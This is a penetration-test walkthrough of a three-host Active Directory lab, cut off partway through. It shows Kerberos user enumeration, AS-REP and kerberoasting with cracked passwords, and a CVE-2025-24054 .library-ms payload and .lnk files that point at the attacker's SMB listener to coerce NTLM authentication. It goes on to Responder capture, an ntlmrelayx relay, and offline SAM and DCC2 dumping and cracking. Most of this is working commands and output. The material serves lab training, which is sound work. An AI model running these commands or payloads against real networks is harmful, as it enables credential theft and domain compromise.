# HackSmarter Triathlon By Syntropy Security

## Executive Summary

Triathlon is a three-host Active Directory penetration test with no starting credentials and one scope question: recover the krbtgt NTLM hash. The estate is a Windows Server 2022 domain, `tri.lab`, dressed as the internal network of a U.S. Elite Triathlon National Team and split across an IIS file host (BIKE-SRV), a domain controller (RUN-SRV), and a certificate authority (SWIM-SRV). The chain runs public-roster OSINT into a username list, a blind Kerberos roast that unlocks `j.reed`, a writable share on the CA host that coerces a domain user into authenticating to me, an SMB relay into the file server, a cached-credential crack that promotes to local administrator on the CA, ESC7 certificate-authority role abuse that mints a domain-admin certificate, and a final DCSync of krbtgt. The distinctive wrinkle is that I staged CVE-2025-24054 first, a Windows Explorer `.library-ms` NTLM leak built to slip past filters that block `.lnk` files, and it never fired; the `.lnk` icon-UNC technique was the fallback and worked within seconds. The other deliberate choice was the CA door: I opened ESC7 through my local Administrator rights on the CA host, not a stolen CA key for a golden certificate. Every command below is reproduced from the operator run log.

## Background

The brief names a domain and one objective: pull the krbtgt hash off the DC at `10.1.216.86`. The three hosts are not interchangeable, and understanding why shapes the whole route. BIKE-SRV is a member file and IIS server whose SMB signing is enabled but not required, which is what makes it a viable relay target. SWIM-SRV runs the Enterprise CA, `tri-CA`, and the lab keeps that CA on its own host, separate from the DC, so certificate-authority authority and Kerberos authority live on different machines. RUN-SRV is the domain controller, where signing is required and where krbtgt lives. The lab hands the operator no credentials, so the opening moves are discovery: enumerate users, find a principal that can be roasted or relayed, then walk the trust graph from a plain domain user to the certificate authority and finally to the domain controller. The theme points at one public data source, the 2025 U.S. Elite Triathlon National Team roster, which is the first place to look for names.

```mermaid
flowchart LR
  A["j.reed"] -- "blind kerberoast via t.spivey TGT" --> B["j.reed:Utah123"]
  B -- "TransitionZone$ WRITE" --> C["e.ackerlund NTLM capture"]
  C -- "SMB relay to BIKE, signing not required" --> D["RID 500 hash"]
  D -- "secretsdump -> DCC2 crack" --> E["m.pearson:2silver"]
  E -- "local admin on CA -> ManageCA" --> F["ESC7 -> j.reed_adm"]
  F -- "DCSync" --> G["krbtgt NTLM (SCOPE ANSWER)"]
```

## Contents

1. Recon
2. Username enumeration from the public roster
3. AS-REP roast and blind kerberoast
4. Share enumeration
5. CVE-2025-24054 test and the `.lnk` fallback
6. Relay to BIKE-SRV, SAM dump, and the DCC2 crack
7. ESC7
8. DCSync krbtgt
9. What I learned

## 1. Recon

Three IPs and one domain. I scanned each host with version detection and the default scripts, writing the full output to `recon/`.

<pre>
nmap -sC -sV -Pn -p 80,135,139,445,3389,5985,49667,49669 10.1.98.115 -oN recon/bike-full.txt
nmap -sC -sV -Pn -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389 10.1.216.86 -oN recon/run-full.txt
nmap -sC -sV -Pn -p 135,139,445,3389,5985 10.1.55.119 -oN recon/swim-full.txt
</pre>

BIKE-SRV (`10.1.98.115`) is the noisiest host. TCP 80 answers with `Microsoft IIS httpd 10.0` and the bare `IIS Windows Server` page, and the `http-methods` script flags `TRACE` as a risky method. Alongside that sit 135 (RPC), 139 and 445 (SMB), 3389 (RDP), 5985 (WinRM), and two high RPC endpoints at 49667 and 49669. The RDP NTLM metadata gives up more than the ports: `Target_Name: TRI`, `DNS_Domain_Name: tri.lab`, `DNS_Computer_Name: BIKE-SRV.tri.lab`, and `Product_Version: 10.0.20348`, which is Windows Server 2022. The port scan has just handed me the domain name and the computer's fully qualified name.

RUN-SRV (`10.1.216.86`) is unmistakably the DC. It holds 53 (DNS, `Simple DNS Plus`), 88 (Kerberos), 389 and 636 (LDAP and LDAPS), 3268 and 3269 (Global Catalog), 464 (kpasswd), 593 (RPC over HTTP), 9389 (AD Web Services), and the usual RPC range. LDAP advertises `Domain: tri.lab, Site: Default-First-Site-Name`, and the LDAPS certificate is issued by `CN=tri-CA/domainComponent=tri`. That single issuer string is the first hint that a certificate authority exists on the network, and it is not on this host.

SWIM-SRV (`10.1.55.119`) is quiet. Only 135, 139, 445, 3389, 5985, and one high RPC endpoint at 55573 answer. Nothing ICMP-related returns, and even a good chunk of the RPC range is filtered, but SMB, LDAPS, and RPC still reach it well enough to work. On its own, the port list looks like a plain member server.

The service mix is ordinary; the interesting line in all three scans is the SMB signing mode. Raw nmap output is the authority here:

<pre>
nmap -Pn -p 445 --script smb2-security-mode 10.1.98.115 10.1.216.86 10.1.55.119
</pre>

<pre>
10.1.98.115 (BIKE-SRV): |_    Message signing enabled but not required
10.1.216.86 (RUN-SRV):  |_    Message signing enabled and required
10.1.55.119 (SWIM-SRV): |_    Message signing enabled but not required
</pre>

That is the relay gate. RUN-SRV requires signing, so relaying an authentication to the DC fails at the first packet. BIKE-SRV and SWIM-SRV only enable it, which means they accept unsigned SMB sessions and can be relayed to. It is easy to misread this earlier, so a note on tooling: NetExec prints `(signing:True)` when signing is merely enabled, which reads like "signing required" but is not. The `signing:True` label appears for BIKE, RUN, and SWIM alike in its output:

<pre>
nxc smb 10.1.98.115 10.1.216.86 10.1.55.119
</pre>

<pre>
SMB  10.1.98.115   445  BIKE-SRV  [*] Windows Server 2022 Build 20348 x64 (name:BIKE-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB  10.1.55.119   445  SWIM-SRV  [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB  10.1.216.86   445  RUN-SRV   [*] Windows Server 2022 Build 20348 x64 (name:RUN-SRV) (domain:tri.lab) (signing:True) (SMBv1:None) (Null Auth:True)
SMB  10.1.98.115   445  BIKE-SRV  [-] tri.lab\: STATUS_ACCESS_DENIED
SMB  10.1.55.119   445  SWIM-SRV  [-] tri.lab\: STATUS_ACCESS_DENIED
SMB  10.1.216.86   445  RUN-SRV   [+] tri.lab\:
</pre>

The same run also answers the null-session question. With no credentials supplied, NetExec attempts an anonymous bind: BIKE and SWIM reject it, and RUN-SRV accepts it outright, tagged `Null Auth:True`. A DC that allows null SMB means anonymous LDAP and RPC enumeration are worth a try, but the LDAP paths I test below require a real bind.

<p align="center">
  <img src="images/01-recon-smb-signing.png" alt="nmap smb2-security-mode showing BIKE and SWIM as enabled but not required and RUN as required, plus the nxc null-auth three-host run" width="700">
  <br>
  <sub><i>Figure 1: The SMB signing gate, enabled-only on BIKE and SWIM and required on the DC, and the one host that accepts a null session.</i></sub>
</p>

Now that the scans have named the domain and the hosts, I pin them so every later command can use names.

<pre>
sudo tee -a /etc/hosts >/dev/null <<'EOF'
10.1.216.86 RUN-SRV.tri.lab RUN-SRV tri.lab
10.1.98.115 BIKE-SRV.tri.lab BIKE-SRV
10.1.55.119 SWIM-SRV.tri.lab SWIM-SRV
EOF
</pre>

With the hosts resolvable and the signing picture clear, the only missing ingredient is a username.

## 2. Username enumeration from the public roster

The lab names its theme, the 2025 U.S. Elite Triathlon National Team, so the roster is the natural first research step. The team's public page lists its athletes by name, and a national-team roster is exactly the kind of data an organization forgets it is publishing. I pulled the roster, distilled the four personal names that the lab is built around into `usernames-raw.txt`, and used them as the seed list.

<pre>
cat usernames-raw.txt
</pre>

<pre>
Jocelyn Reed
Maya Pearson
Thomas Spivey
Erik Ackerlund
</pre>

Corporate accounts are rarely the full first name, so I generated three common formats for each person: first name, `f.last`, and `first.last`. A short awk one-liner does it, and unlike a dedicated username tool it is present on any Kali image, which keeps the step reproducible.

<pre>
awk '{first=tolower($1); last=tolower($2); print first; print substr(first,1,1)"."last; print first"."last}' usernames-raw.txt | sort -u > usernames-variants.txt
cat usernames-variants.txt
</pre>

<pre>
e.ackerlund
erik
erik.ackerlund
j.reed
jocelyn
jocelyn.reed
m.pearson
maya
maya.pearson
t.spivey
thomas
thomas.spivey
</pre>

Twelve candidates. Kerbrute asks the KDC whether each one exists, and the KDC answers without needing a password.

<pre>
kerbrute userenum -d tri.lab --dc 10.1.216.86 -t 100 usernames-variants.txt
</pre>

<pre>
2026/12/24 21:40:13 >  Using KDC(s):
2026/12/24 21:40:13 >   10.1.216.86:88
2026/12/24 21:40:13 >  [+] VALID USERNAME:  e.ackerlund@tri.lab
2026/12/24 21:40:13 >  [+] VALID USERNAME:  m.pearson@tri.lab
2026/12/24 21:40:13 >  [+] VALID USERNAME:  t.spivey@tri.lab
2026/12/24 21:40:18 >  [+] VALID USERNAME:  j.reed@tri.lab
2026/12/24 21:40:18 >  Done! Tested 12 usernames (4 valid) in 5.586 seconds
</pre>

Four of twelve are real: `e.ackerlund`, `j.reed`, `m.pearson`, and `t.spivey`. Twelve candidates is small, and that is the point. The roster is short enough that a focused list beats a giant one, and every valid account traces back to published team data rather than to guesswork or table-dumping.

<p align="center">
  <img src="images/02-kerbrute-users.png" alt="kerbrute userenum showing four valid usernames from a twelve-entry variant list" width="700">
  <br>
  <sub><i>Figure 2: Twelve roster-derived candidates, four valid domain accounts.</i></sub>
</p>

## 3. AS-REP roast and blind kerberoast

The first thing to check with usernames in hand is accounts that do not require Kerberos pre-authentication. An account with `UF_DONT_REQUIRE_PREAUTH` set will return an AS-REP to anyone who asks, and the reply contains material encrypted with the account's own key that can be attacked offline. `GetNPUsers` walks the list and reports who is exposed.

<pre>
impacket-GetNPUsers tri.lab/ -dc-ip 10.1.216.86 -usersfile usernames-variants.txt -no-pass -format hashcat -outputfile loot/asrep.txt
cat loot/asrep.txt
</pre>

<pre>
$krb5asrep$23$t.spivey@TRI.LAB:4c68fcb5c97926267308fd9308c7dba5$fb3c76490566b70cc640ef0fe660fe3975c197f311c69a48ee5228d548384929f737c9949848121761666d1a09da268c5bd846146c78f0014e9584bd4222c67a0bfe5db8507ba05aae6a30f98c0a93d64323189942cbfa96610408e49a9dec08333cd2139364bf9c76a08cb1f29234b142400d93a4c44e1115b09ba99f9922decece8bb994d23b5702ba70e0779b67bc0b9a61dd683a161fce7cc2467d99217a9a59b00e8d174bb4a9895aac260f5b3fdbea65093114d0a597f630fdfc2416069cf46ef4d14edb1b959f6ecf6188855c042f76b20ec24a68fc9144a94c0a4ad2156a
</pre>

`t.spivey` has pre-authentication disabled and will talk to anyone. The hash itself is a dead end. With a random per-request salt and no weak passphrase, that particular AS-REP is not going to fall to a wordlist, and I do not waste time on it. The finding is what matters, not the hash: `t.spivey` holds `UF_DONT_REQUIRE_PREAUTH`, which means the KDC will issue a ticket-granting ticket to that account without a password. That no-pre-auth TGT is the real prize, because a TGT is the credential that unlocks a second, unrelated technique.

Kerberoasting normally needs an authenticated context, but a valid TGT substitutes for one. Each service account with a service principal name gets a ticket encrypted with its own key. `GetUserSPNs` with `-no-preauth t.spivey` requests a TGT for `t.spivey` off the back of the no-pre-auth setting, then uses that TGT to ask the KDC for service tickets, which it saves for offline cracking.

The first attempt was wrong, and the error is worth keeping:

<pre>
impacket-GetUserSPNs tri.lab/ -dc-ip 10.1.216.86 -no-preauth t.spivey -usersfile loot/usernames.txt -request
</pre>

<pre>
[-] Principal: t.spivey - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
</pre>

`-usersfile` expects a list of service principal names, not user accounts. Feeding it a list of usernames asks the KDC about a principal that does not exist, and the KDC correctly says so. The fix is to drop `-usersfile` entirely and let the tool enumerate SPN holders over LDAP instead.

<pre>
impacket-GetUserSPNs tri.lab/ -dc-ip 10.1.216.86 -no-preauth t.spivey -request -outputfile loot/tgs.txt
cat loot/tgs.txt
</pre>

<pre>
$krb5tgs$23$*j.reed$TRI.LAB$j.reed*$309aba46084845637c52d2c16f6a150e$eb56214be9efadbbbe8f8b651062e013791ec4d9d17b7dc13440db9dd8ad043303e573d194fb733ee7bb2888d88f87b168b9696f090b96ba322168896d0ffddace9505c835f5cf52d6b16bb61faadc644487caebb090c70efaa58a286e05486422deed0abab1db2eb686bc91ababe93d02422515161fcbdf42b851027b306f0d04dce0fff8500b2e5ff59ef94a5c00bb420aed5b2568888335a5b954365103efbb9a9509a63d2f0b0ad95cf7a08fd8adad098ec7e97550b91ef5ab820b2247d6170aa21c92751c12ad23025074023b7f2fa78a32a2ac84a18ad5070d0ea15856f4391832c634ca4f2cd06a8b9ded812441978a561eb6241c8fcd4d6824d446c218a2ef1a6e834423ddc52bd1b07ad11056a212caa72bca936126e9f880e7eb3d0a34f4e740fd029115428fc2569f67dc428cd1c6303129fa807ed742cef22bc09348f669b55b09111470514b4aae9232f0126c87165b2c917666fd362c17a9c7e08878491ab77340cd24be42d3c58dde293a9f45e730a0028e5c4086de583bc0d1ed9258a80ef87c746e6629731e765062218028bb8647a3bd222bf1369f37a2a0654d903b6168352ac15e208394befc458daf81005102a9d358e556109cd62a34d329eafa1bf2c0f680c73e8024de6f10690fe43422ea70a996321ca19f660650d18256dcee8ecb3bb27a778ddfd6e5fac2f067f41df64be2357c6d3be51fc41289de6faa75739a6e57194fa84b7d9dc06a746fd28176047528afd04df375ab08d2a1a26457cfda3b02bcc2f72e5e8b80937e9862cb70f61dd05766d20d9c7db3b859666193990fdce18772cd2f5cf62b30753dfc1649d2c5dbb0f998aa05ba38be602e0c4b73e8be61bcfccaba5d37a9f19279c01ba8615cef5f983ae9cd06c368edc375de3e702ba87e9ceac8bc8edcf8378e0fdb3246fd733a8065be87698ce3012234b126eae8b49451c32c080c7ba890a1dda1ffb1ce6ef65508dbcffc36e1c543e1f0cc97d6e5e27408dea805569a52a1b83aa77848139477a2f0d7097154119c221d01170b3038dc9cfcdf4eacf8d24b444d13b68ad2d7445b7842ba537e02d08b7273206efc0a668a47b92770ec2ccc4b6108c09f920fdcc8c7c05842f0ce93442b2edde0a4f46eccc56925958224f52bc217416f39b836185b6ce4ece622c17bf6cd185bac3f24213c9409778c9fa54d721d871f6d2a55da85443371482bd74e0405439477cd9df23b462c7df236fc73ff587202ace2eb1ae891af17d5ac811e744d9194f137232aa22384ed352cf0aafda8b7702d380766029ff5caa8d548120fce8ee663438114501411b9f261d0d401ef95bc708323dae1e3793ad039874b21f8c9044481938355d23019281e4b289a72e2
</pre>

That is a service ticket for `j.reed` (`$krb5tgs$23$*j.reed$TRI.LAB$j.reed*`), encrypted with that account's RC4 key. RC4 service tickets are fast to attack, so a rule-based hashcat run over rockyou is enough.

<pre>
hashcat -m 13100 loot/tgs.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 13100 loot/tgs.txt --show
</pre>

<pre>
$krb5tgs$23$*j.reed$TRI.LAB$j.reed*$309aba46084845637c52d2c16f6a150e$eb56214be9efadbbbe8f8b651062e013791ec4d9d17b7dc13440db9dd8ad043303e573d194fb733ee7bb2888d88f87b168b9696f090b96ba322168896d0ffddace9505c835f5cf52d6b16bb61faadc644487caebb090c70efaa58a286e05486422deed0abab1db2eb686bc91ababe93d02422515161fcbdf42b851027b306f0d04dce0fff8500b2e5ff59ef94a5c00bb420aed5b2568888335a5b954365103efbb9a9509a63d2f0b0ad95cf7a08fd8adad098ec7e97550b91ef5ab820b2247d6170aa21c92751c12ad23025074023b7f2fa78a32a2ac84a18ad5070d0ea15856f4391832c634ca4f2cd06a8b9ded812441978a561eb6241c8fcd4d6824d446c218a2ef1a6e834423ddc52bd1b07ad11056a212caa72bca936126e9f880e7eb3d0a34f4e740fd029115428fc2569f67dc428cd1c6303129fa807ed742cef22bc09348f669b55b09111470514b4aae9232f0126c87165b2c917666fd362c17a9c7e08878491ab77340cd24be42d3c58dde293a9f45e730a0028e5c4086de583bc0d1ed9258a80ef87c746e6629731e765062218028bb8647a3bd222bf1369f37a2a0654d903b6168352ac15e208394befc458daf81005102a9d358e556109cd62a34d329eafa1bf2c0f680c73e8024de6f10690fe43422ea70a996321ca19f660650d18256dcee8ecb3bb27a778ddfd6e5fac2f067f41df64be2357c6d3be51fc41289de6faa75739a6e57194fa84b7d9dc06a746fd28176047528afd04df375ab08d2a1a26457cfda3b02bcc2f72e5e8b80937e9862cb70f61dd05766d20d9c7db3b859666193990fdce18772cd2f5cf62b30753dfc1649d2c5dbb0f998aa05ba38be602e0c4b73e8be61bcfccaba5d37a9f19279c01ba8615cef5f983ae9cd06c368edc375de3e702ba87e9ceac8bc8edcf8378e0fdb3246fd733a8065be87698ce3012234b126eae8b49451c32c080c7ba890a1dda1ffb1ce6ef65508dbcffc36e1c543e1f0cc97d6e5e27408dea805569a52a1b83aa77848139477a2f0d7097154119c221d01170b3038dc9cfcdf4eacf8d24b444d13b68ad2d7445b7842ba537e02d08b7273206efc0a668a47b92770ec2ccc4b6108c09f920fdcc8c7c05842f0ce93442b2edde0a4f46eccc56925958224f52bc217416f39b836185b6ce4ece622c17bf6cd185bac3f24213c9409778c9fa54d721d871f6d2a55da85443371482bd74e0405439477cd9df23b462c7df236fc73ff587202ace2eb1ae891af17d5ac811e744d9194f137232aa22384ed352cf0aafda8b7702d380766029ff5caa8d548120fce8ee663438114501411b9f261d0d401ef95bc708323dae1e3793ad039874b21f8c9044481938355d23019281e4b289a72e2:Utah123
</pre>

`j.reed:Utah123`. A roasted service ticket is only as strong as the password behind it, and this one is short. The no-pre-auth weakness on `t.spivey` turned a blind roast into a working credential.

<p align="center">
  <img src="images/03-asrep-kerberoast-crack.png" alt="AS-REP for t.spivey, the j.reed service ticket, and the hashcat -show line ending in Utah123" width="700">
  <br>
  <sub><i>Figure 3: The AS-REP dead end, the blind kerberoast it enabled, and the cracking result for j.reed.</i></sub>
</p>

## 4. Share enumeration

With `j.reed` I have a real domain session, so the next step is to see what that session can reach. I enumerate shares on all three hosts, but SWIM-SRV is the interesting one.

<pre>
nxc smb 10.1.55.119 -u j.reed -p Utah123 --shares
</pre>

<pre>
SMB  10.1.55.119  445  SWIM-SRV  [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB  10.1.55.119  445  SWIM-SRV  [+] tri.lab\j.reed:Utah123
SMB  10.1.55.119  445  SWIM-SRV  [*] Enumerated shares
SMB  10.1.55.119  445  SWIM-SRV  Share           Permissions     Remark
SMB  10.1.55.119  445  SWIM-SRV  -----           -----------     ------
SMB  10.1.55.119  445  SWIM-SRV  ADMIN$                          Remote Admin
SMB  10.1.55.119  445  SWIM-SRV  C$                              Default share
SMB  10.1.55.119  445  SWIM-SRV  IPC$            READ            Remote IPC
SMB  10.1.55.119  445  SWIM-SRV  TransitionZone$ READ,WRITE
</pre>

`TransitionZone$` is readable and writable by `j.reed`. Remember what SWIM-SRV is: the certificate authority. A share on the CA host that any domain user can write to is a foothold, because anything dropped there sits in front of the people who work on that server. The share name is a nudge. A transition zone is where files are staged and handled, which is exactly the kind of place where a person opens what they find.

<p align="center">
  <img src="images/04-shares-transitionzone.png" alt="nxc share enumeration on SWIM-SRV showing TransitionZone$ with READ,WRITE for j.reed" width="700">
  <br>
  <sub><i>Figure 4: The CA host's TransitionZone$ is writable by an ordinary domain user.</i></sub>
</p>

## 5. CVE-2025-24054 test and the `.lnk` fallback

A writable share plus domain users who browse it is a file-based NTLM coercion surface, and 2025 added a new file format to reach it. CVE-2025-24054 is a Windows Explorer NTLM leak that fires when a `.library-ms` file is previewed. The library file is plain XML; its `<simpleLocation><url>` element names a location, and when Explorer resolves it, the shell initiates an SMB connection to whatever host that URL points at. Point the URL at my own SMB listener and the victim's NetNTLMv2 response arrives at my door. The reason I tested this before the older `.lnk` trick is filter evasion: `.library-ms` files frequently slip past content filters that have blocked `.lnk` for years, so if the older path is patched out, this one may still walk through.

I generated the payload with a local script that builds the XML and wraps it in a zip, then uploaded it to the writable share.

<pre>
python3 cve-2025-24054.py --file 2026_Team_Roster --target '\\10.200.151.125\shared' --zip exploit.zip
unzip -o exploit.zip
cat 2026_Team_Roster.library-ms
</pre>

<pre>
&lt;?xml version="1.0" encoding="UTF-8"?&gt;
&lt;libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"&gt;
  &lt;searchConnectorDescriptionList&gt;
    &lt;searchConnectorDescription&gt;
      &lt;simpleLocation&gt;
        &lt;url&gt;\\10.200.151.125\shared&lt;/url&gt;
      &lt;/simpleLocation&gt;
    &lt;/searchConnectorDescription&gt;
  &lt;/searchConnectorDescriptionList&gt;
&lt;/libraryDescription&gt;
</pre>

The URL resolves to my SMB server on `10.200.151.125`. Anything that touches this file and tries to open the library reachability check will authenticate to me. I armed Responder on `tun0` and dropped the file onto `TransitionZone$` as `j.reed`.

<pre>
sudo responder -I tun0 -v
smbclient '//10.1.55.119/TransitionZone$' -U 'tri.lab\j.reed%Utah123' -c 'put 2026_Team_Roster.library-ms 2026_Team_Roster.library-ms; ls'
</pre>

I waited ten minutes with Responder listening. Nothing arrived from `e.ackerlund`. I tried the archive-extraction variant, uploading the same `.library-ms` inside its zip so that the file would only become a library after extraction, which is a common trigger for this class. Same result. The 2025 parser did not fire in this environment.

A dead end here is information, not failure. The `TransitionZone$` share is still writable, `e.ackerlund` still browses it, and file-based coercion still works with the older format. I fell back to the standard `.lnk` icon-UNC technique. A shortcut file can carry an icon path that points to a UNC location; when Explorer renders the shortcut to draw its icon, it resolves that path and authenticates. I generated a shortcut whose icon points at my SMB listener and uploaded it under a fresh name.

<pre>
python3 /home/kali/Documents/HTB/Flight/ntlm_theft/ntlm_theft.py --generate lnk --server 10.200.151.125 --filename eackerlund-coerce
smbclient '//10.1.55.119/TransitionZone$' -U 'tri.lab\j.reed%Utah123' -c 'put eackerlund-coerce/eackerlund-coerce.lnk eackerlund-coerce.lnk; ls'
</pre>

It fired immediately. Responder captured `e.ackerlund`'s NetNTLMv2 within seconds of the file landing on the share.

<pre>
[SMB] NTLMv2-SSP Client   : 10.1.55.119
[SMB] NTLMv2-SSP Username : TRI\e.ackerlund
[SMB] NTLMv2-SSP Hash     : e.ackerlund::TRI:1122334455667788:5D100B14DC53BD2E758E214F764D8981:010100000000000080B13FA8F593DD01BECAD47CE78019650000000002000800390043005A00410001001E00570049004E002D0033003500340031003600320033004A00480057004F0004003400570049004E002D0033003500340031003600320033004A00480057004F002E00390043005A0041002E004C004F00430041004C0003001400390043005A0041002E004C004F00430041004C0005001400390043005A0041002E004C004F00430041004C000700080080B13FA8F593DD010600040002000000080030003000000000000000000000000020000002BCA5D7006473D347842A44CC875E2FB7A4828EE747A224B73DF602D85BF5340A001000000000000000000000000000000000000900260063006900660073002F00310030002E003200300030002E003100350031002E003100320035000000000000000000
</pre>

The attack path pivoted; the methodology stayed intact. The intended technique was tested first, its failure was measured, and the fallback was the same class of bug in an older wrapper that still works.

<p align="center">
  <img src="images/05-s2-cve-responder.png" alt="The .library-ms payload XML and Responder capturing e.ackerlund's NetNTLMv2 from the .lnk fallback" width="700">
  <br>
  <sub><i>Figure 5: The CVE-2025-24054 library payload staged first, and the .lnk fallback that captured e.ackerlund.</i></sub>
</p>

Note the challenge in that capture, `1122334455667788`. That is Responder's fixed challenge, so the value I hold is bound to a challenge I chose and cannot be replayed or relayed as a fresh authentication. It is real evidence of coercion and an offline-cracking candidate, and it stops there. The relay needs a new authentication event against a listener that owns TCP 445, which is the next section.

## 6. Relay to BIKE-SRV, SAM dump, and the DCC2 crack

The relay target is settled by the signing data from recon. NetExec prints `signing:True` for all three hosts, but that label only means signing is enabled, and nmap showed the detail: BIKE-SRV is enabled-but-not-required, RUN-SRV is required, SWIM-SRV is enabled-but-not-required. Signing required is the actual block, so RUN-SRV is out as a target. SWIM-SRV can be relayed to, but it is the source, not the target. Relaying `e.ackerlund` back to the same host he is sitting on gives no path forward. That leaves BIKE-SRV, enabled-only and signed-in-name-only, as the relay target.

Responder and a relay cannot share TCP 445, so I stop Responder first and hand the port to `ntlmrelayx`.

<pre>
sudo impacket-ntlmrelayx -t smb://10.1.98.115 -smb2support
</pre>

A captured hash cannot be fed in, so I need `e.ackerlund` to authenticate again. I drop a fresh shortcut with a new name onto the share, and he browses it a second time. A new authentication event arrives, and the relay carries it to BIKE.

<pre>
smbclient '//10.1.55.119/TransitionZone$' -U 'tri.lab\j.reed%Utah123' -c 'put eackerlund-relay2/eackerlund-relay2.lnk eackerlund-relay2.lnk; ls'
</pre>

<pre>
[*] (SMB): Received connection from 10.1.55.119, attacking target smb://10.1.98.115
[*] (SMB): Authenticating connection from TRI/E.ACKERLUND@10.1.55.119 against smb://10.1.98.115 SUCCEED [1]
</pre>

`e.ackerlund` is a local administrator on BIKE-SRV, so the relayed session lands with administrative rights and `ntlmrelayx` starts the SAM dump. Then it hung. The log stopped at one line and never moved:

<pre>
[*] Target system bootKey: 0x841dce84254e425358d2d10fe21645b2
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
[*] Calculating HashedBootKey from SAM
</pre>

The plain auto-dump stalls at "Calculating HashedBootKey from SAM". This is a remote-hive read problem in the impacket path, where the tool stops making progress reading the SAM hive over the relayed session and never returns. I confirmed it twice: once with the direct relay, once with a `secretsdump` over a SOCKS session, the same hang each time. Rather than fight the live read, I stopped asking the tool to dump and instead pulled the hive files myself and did the work offline. That is the durable operator pattern for this stall.

First I restart `ntlmrelayx` in SOCKS mode so it keeps the authenticated session addressable as a proxy.

<pre>
sudo impacket-ntlmrelayx -t smb://10.1.98.115 -smb2support -socks -socks-port 1080
</pre>

I trigger one more fresh shortcut so the relay holds a live session, then point my tooling at the SOCKS proxy.

<pre>
smbclient '//10.1.55.119/TransitionZone$' -U 'tri.lab\j.reed%Utah123' -c 'put eackerlund-relay3/eackerlund-relay3.lnk eackerlund-relay3.lnk; ls'
</pre>

<pre>
cat << 'EOF' > proxychains.conf
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF
</pre>

Through the relayed session I save the registry hives with `impacket-reg`. The relayed logon carries local administrator rights, so the saves succeed, and the hive files land on my machine.

<pre>
proxychains4 -f proxychains.conf impacket-reg 'TRI/E.ACKERLUND@10.1.98.115' -no-pass save 'HKLM\SAM' SAM.save
proxychains4 -f proxychains.conf impacket-reg 'TRI/E.ACKERLUND@10.1.98.115' -no-pass save 'HKLM\SYSTEM' SYSTEM.save
proxychains4 -f proxychains.conf impacket-reg 'TRI/E.ACKERLUND@10.1.98.115' -no-pass save 'HKLM\SECURITY' SECURITY.save
</pre>

With the hives local, the SAM comes apart offline with no network in the loop, which is why it no longer hangs.

<pre>
impacket-secretsdump -sam SAM.save -system SYSTEM.save LOCAL
</pre>

<pre>
[*] Target system bootKey: 0x841dce84254e425358d2d10fe21645b2
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9a6434f863c1835d5f1baf39a544ad57:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:d7da45674bae3a0476c0f64b67121f7d:::
</pre>

BIKE-SRV's local Administrator, RID 500, is `9a6434f863c1835d5f1baf39a544ad57`. The hash is the pivot, and it is the last thing this file server has to give.

<p align="center">
  <img src="images/06-s3-ntlmrelayx-sam.png" alt="ntlmrelayx relay SUCCEED for e.ackerlund against BIKE-SRV and the dumped Administrator RID 500 hash" width="700">
  <br>
  <sub><i>Figure 6: The relayed administrative session and the offline SAM dump of the RID 500 hash.</i></sub>
</p>

A local Administrator hash on one member server does not go far on its own. What makes it valuable is what BIKE-SRV cached. The SECURITY hive holds the local cache of domain logon secrets, and DCC2 entries are the domain equivalent of a cached credential, kept in the registry so a user can still log in when the DC is unreachable. The domain-cache entries survive on every workstation and server a user has logged into, which is why a single compromised host is worth so much. Pulling the same hive offline exposes them.

<pre>
impacket-secretsdump -sam SAM.save -system SYSTEM.save -security SECURITY.save LOCAL
</pre>

<pre>
[*] Dumping cached domain logon information (domain/username:hash)
TRI.LAB/Administrator:$DCC2$10240#Administrator#9ba54f4ea00cab3cd7afc83b1a2ee62d: (2025-10-03 22:30:08+00:00)
TRI.LAB/m.pearson:$DCC2$10240#m.pearson#05b458fcb2ebb0869a4979097a6bedaa: (2025-10-06 05:25:20+00:00)
</pre>

`m.pearson` had logged into BIKE-SRV, and the cached value is a DCC2 hash. DCC2, or Domain Cached Credentials version 2, is a PBKDF2-style construction: the password is first runs through an MD4-style transform that yields the NTLM value, then that value is combined with the username and mixed through 10240 rounds of HMAC-SHA1. The 10240 rounds are what make it slow to attack compared to an NTLM hash, but the space to search is the same, so a wordlist still works if the password is weak. The hashcat mode for it is 2100.

<pre>
cat loot/mpearson.dcc2
hashcat -m 2100 loot/mpearson.dcc2 /usr/share/wordlists/rockyou.txt
hashcat -m 2100 loot/mpearson.dcc2 --show
</pre>

<pre>
$DCC2$10240#m.pearson#05b458fcb2ebb0869a4979097a6bedaa
$DCC2$10240#m.pearson#05b458fcb2ebb0869a4979097a6bedaa:2silver
</pre>

`m.pearson:2silver`. Now I test what a plain domain user with that password can do on the CA host.

<pre>
nxc smb 10.1.55.119 -u m.pearson -p 2silver --local-group Administrators
</pre>

<pre>
SMB  10.1.55.119  445  SWIM-SRV  [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB  10.1.55.119  445  SWIM-SRV  [+] tri.lab\m.pearson:2silver (Pwn3d!)
SMB  10.1.55.119  445  SWIM-SRV  [*] Enumerating with SAMRPC protocol
SMB  10.1.55.119  445  SWIM-SRV  [*] Querying group: Administrators
SMB  10.1.55.119  445  SWIM-SRV  [+] Enumerated users of local groups: Administrators
SMB  10.1.55.119  445  SWIM-SRV  S-1-5-21-3270335275-1055592079-134524739-500 - Administrator
SMB  10.1.55.119  445  SWIM-SRV  S-1-5-21-542797205-3952052766-1175187200-512 - Domain Admins
SMB  10.1.55.119  445  SWIM-SRV  S-1-5-21-542797205-3952052766-1175187200-1106 - m.pearson
</pre>

